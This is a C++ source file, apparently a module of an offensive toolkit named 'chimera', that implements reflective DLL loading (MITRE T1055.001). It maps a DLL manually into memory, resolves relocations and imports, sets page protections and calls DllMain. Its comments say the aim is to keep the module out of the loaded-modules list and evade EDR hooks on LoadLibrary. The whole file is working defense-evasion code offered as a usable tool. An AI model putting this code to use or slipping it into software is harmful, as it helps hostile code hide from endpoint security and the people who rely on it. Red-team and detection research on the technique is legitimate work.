// Reflective DLL Loading — MITRE T1055.001
//
// Manually map a DLL into our own process without using LoadLibrary. The DLL
// never touches disk, never appears in the module list (PEB Ldr), and never
// triggers LoadLibrary-observing EDR hooks.
//
// Steps:
//   1. Read DLL from disk (or receive over network)
//   2. Allocate memory sized to DLL's SizeOfImage
//   3. Copy headers + each section to its VirtualAddress
//   4. Process base relocations (IMAGE_DIRECTORY_ENTRY_BASERELOC)
//   5. Resolve imports (IAT walk)
//   6. Apply per-section page protections
//   7. Call DllMain with DLL_PROCESS_ATTACH

#include "common.h"
#include <cstring>
#include <string>

typedef BOOL(WINAPI* DllMain_t)(HINSTANCE, DWORD, LPVOID);

static bool process_relocations(BYTE* base, PIMAGE_NT_HEADERS nt) {
    ULONG_PTR delta = reinterpret_cast<ULONG_PTR>(base) - nt->OptionalHeader.ImageBase;
    if (delta == 0) return true;

    IMAGE_DATA_DIRECTORY reloc_dir =
        nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (reloc_dir.Size == 0) return true;

    auto* reloc = reinterpret_cast<PIMAGE_BASE_RELOCATION>(base + reloc_dir.VirtualAddress);
    while (reloc->VirtualAddress) {
        DWORD count = (reloc->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        auto* entries = reinterpret_cast<WORD*>(reloc + 1);
        for (DWORD i = 0; i < count; ++i) {
            WORD type = entries[i] >> 12;
            WORD off  = entries[i] & 0x0FFF;
            if (type == IMAGE_REL_BASED_DIR64) {
                auto* patch = reinterpret_cast<ULONG_PTR*>(base + reloc->VirtualAddress + off);
                *patch += delta;
            } else if (type == IMAGE_REL_BASED_HIGHLOW) {
                auto* patch = reinterpret_cast<DWORD*>(base + reloc->VirtualAddress + off);
                *patch += static_cast<DWORD>(delta);
            }
        }
        reloc = reinterpret_cast<PIMAGE_BASE_RELOCATION>(
            reinterpret_cast<BYTE*>(reloc) + reloc->SizeOfBlock);
    }
    return true;
}

static bool resolve_imports(BYTE* base, PIMAGE_NT_HEADERS nt) {
    IMAGE_DATA_DIRECTORY imp_dir =
        nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (imp_dir.Size == 0) return true;

    auto* desc = reinterpret_cast<PIMAGE_IMPORT_DESCRIPTOR>(base + imp_dir.VirtualAddress);
    while (desc->Name) {
        const char* dll_name = reinterpret_cast<const char*>(base + desc->Name);
        HMODULE hDll = LoadLibraryA(dll_name);
        if (!hDll) { ch_err("Failed to load import: %s", dll_name); return false; }

        auto* oft = reinterpret_cast<PIMAGE_THUNK_DATA>(
            base + (desc->OriginalFirstThunk ? desc->OriginalFirstThunk : desc->FirstThunk));
        auto* ft  = reinterpret_cast<PIMAGE_THUNK_DATA>(base + desc->FirstThunk);

        while (oft->u1.AddressOfData) {
            FARPROC proc = nullptr;
            if (IMAGE_SNAP_BY_ORDINAL(oft->u1.Ordinal)) {
                proc = GetProcAddress(hDll, reinterpret_cast<LPCSTR>(IMAGE_ORDINAL(oft->u1.Ordinal)));
            } else {
                auto* imp_by_name = reinterpret_cast<PIMAGE_IMPORT_BY_NAME>(base + oft->u1.AddressOfData);
                proc = GetProcAddress(hDll, imp_by_name->Name);
            }
            if (!proc) return false;
            ft->u1.Function = reinterpret_cast<ULONG_PTR>(proc);
            ++oft; ++ft;
        }
        ++desc;
    }
    return true;
}

static void apply_section_protections(BYTE* base, PIMAGE_NT_HEADERS nt) {
    auto sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++sec) {
        DWORD protect = PAGE_READONLY;
        bool exec  = (sec->Characteristics & IMAGE_SCN_MEM_EXECUTE) != 0;
        bool read  = (sec->Characteristics & IMAGE_SCN_MEM_READ)    != 0;
        bool write = (sec->Characteristics & IMAGE_SCN_MEM_WRITE)   != 0;
        if (exec && write)      protect = PAGE_EXECUTE_READWRITE;
        else if (exec && read)  protect = PAGE_EXECUTE_READ;
        else if (write)         protect = PAGE_READWRITE;
        else if (read)          protect = PAGE_READONLY;

        DWORD old = 0;
        VirtualProtect(base + sec->VirtualAddress, sec->Misc.VirtualSize, protect, &old);
    }
}

int cmd_reflective(int argc, char** argv) {
    const char* dll_path = nullptr;
    for (int i = 1; i < argc; ++i) {
        if (std::strcmp(argv[i], "--dll") == 0 && i + 1 < argc) dll_path = argv[++i];
        else if (std::strcmp(argv[i], "--help") == 0) {
            printf("Usage: chimera reflective --dll <dll_path>\n");
            return 0;
        }
    }
    if (!dll_path) { ch_err("--dll required"); return 1; }

    std::wstring wpath(dll_path, dll_path + std::strlen(dll_path));
    auto bytes = ch_read_file(wpath);
    if (bytes.empty()) { ch_err("Failed to read DLL"); return 1; }
    ch_info("DLL loaded from disk: %zu bytes", bytes.size());

    auto* dos = reinterpret_cast<PIMAGE_DOS_HEADER>(bytes.data());
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) { ch_err("Not a valid PE"); return 1; }
    auto* nt = reinterpret_cast<PIMAGE_NT_HEADERS>(bytes.data() + dos->e_lfanew);

    BYTE* base = static_cast<BYTE*>(VirtualAlloc(
        nullptr, nt->OptionalHeader.SizeOfImage,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));
    if (!base) { ch_err("VirtualAlloc failed"); return 1; }
    ch_ok("Allocated %lu bytes @ %p", (unsigned long)nt->OptionalHeader.SizeOfImage, base);

    // Copy headers
    std::memcpy(base, bytes.data(), nt->OptionalHeader.SizeOfHeaders);

    // Copy sections
    auto sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++sec) {
        if (sec->SizeOfRawData) {
            std::memcpy(base + sec->VirtualAddress,
                        bytes.data() + sec->PointerToRawData,
                        sec->SizeOfRawData);
        }
    }
    ch_ok("Copied headers + %d sections", nt->FileHeader.NumberOfSections);

    if (!process_relocations(base, nt)) { ch_err("Relocation failed"); return 1; }
    ch_ok("Base relocations processed");

    if (!resolve_imports(base, nt)) { ch_err("Import resolution failed"); return 1; }
    ch_ok("Imports resolved");

    apply_section_protections(base, nt);
    ch_ok("Section page protections applied");

    // Invoke DllMain
    if (nt->OptionalHeader.AddressOfEntryPoint) {
        auto DllMain = reinterpret_cast<DllMain_t>(
            base + nt->OptionalHeader.AddressOfEntryPoint);
        ch_info("Calling DllMain @ %p (DLL_PROCESS_ATTACH)", DllMain);
        DllMain(reinterpret_cast<HINSTANCE>(base), DLL_PROCESS_ATTACH, nullptr);
        ch_ok("DllMain returned.");
    }

    ch_ok("Reflective load complete. DLL is mapped and active at %p.", base);
    ch_info("Module is invisible to PEB Ldr walk — no entry in loaded-modules list.");
    return 0;
}
